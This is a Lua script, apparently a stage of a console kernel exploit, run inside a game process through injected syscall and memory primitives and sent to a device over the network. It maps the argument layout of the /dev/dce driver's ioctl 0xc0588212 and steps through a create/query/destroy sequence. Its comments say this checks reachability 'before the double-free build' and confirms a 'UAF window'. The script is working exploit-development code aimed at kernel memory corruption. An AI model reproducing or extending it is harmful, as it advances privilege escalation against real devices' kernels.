-- F6 v0 shakedown in the GAME process: confirm /dev/dce EOP create/query/destroy (ioctl 0xc0588212).
-- Non-destructive, sequential (no race). Validates reachability + arg layout before the double-free build.
-- ioctl 0xc0588212 (_IOWR, 0x58-byte arg): +0x00 u32 op (0=create,1=destroy,2=query);
--   +0x04 u32 F (gate test F&0x3000; id=(F>>8)&0x3f, valid id 0x10..0x3f); +0x08/+0x10 create OUT (GPU VA,size).
-- Expect: create->0 (GPU VA 0xc80004000, size 0x170), query->0, destroy->0, re-query->-1 (gone).
-- Run: python3 send_lua.py 192.168.48.93 9026 dce_f6_v0.lua

syscall.resolve({ getpid = 20, open = 5, close = 6, ioctl = 54 })

local DCE_IOCTL = 0xc0588212
local ARGLEN = 0x58
local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function cstr(s) local p = memory.alloc(#s+1); for i=1,#s do memory.write_byte(p+i-1, s:byte(i)) end; memory.write_byte(p+#s,0); return p end
local function wr32(p, v)
  memory.write_byte(p+0, v%256); memory.write_byte(p+1, math.floor(v/256)%256)
  memory.write_byte(p+2, math.floor(v/65536)%256); memory.write_byte(p+3, math.floor(v/16777216)%256)
end

local function mkarg(op, F)
  local a = memory.alloc(ARGLEN); for i=0,ARGLEN-1 do memory.write_byte(a+i,0) end
  wr32(a+0, op); wr32(a+4, F); return a
end

function main()
  print("[F6v0] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  local fd = num(syscall.open(cstr("/dev/dce"), 2, 0))  -- O_RDWR
  print("[F6v0] open(/dev/dce,O_RDWR) = " .. fd .. " err=" .. errstr())
  if fd < 0 then print("[F6v0] dce open FAILED - F6 not reachable in game proc"); return end

  local F = 0x1000  -- id = 0x10
  local ca = mkarg(0, F)
  local rc = num(syscall.ioctl(fd, DCE_IOCTL, ca))
  print(string.format("[F6v0] create(id0x10) ret=%d  OUT: GPUVA=0x%x size=0x%x", rc,
    num(memory.read_qword(ca+8)), num(memory.read_qword(ca+0x10))))

  local qa = mkarg(2, F)
  local rq = num(syscall.ioctl(fd, DCE_IOCTL, qa))
  print(string.format("[F6v0] query(id0x10) ret=%d  (0=found)", rq))

  local da = mkarg(1, F)
  local rd = num(syscall.ioctl(fd, DCE_IOCTL, da))
  print(string.format("[F6v0] destroy(id0x10) ret=%d  (0=freed)", rd))

  local qa2 = mkarg(2, F)
  local rq2 = num(syscall.ioctl(fd, DCE_IOCTL, qa2))
  print(string.format("[F6v0] re-query(id0x10) ret=%d  (<0 => gone, UAF window exists)", rq2))

  syscall.close(fd)
  print("[F6v0] VERDICT: " .. ((rc==0 and rq==0 and rd==0) and "F6 EOP lifecycle WORKS in game proc" or "unexpected - check rets"))
  print("[F6v0] done")
end
main()
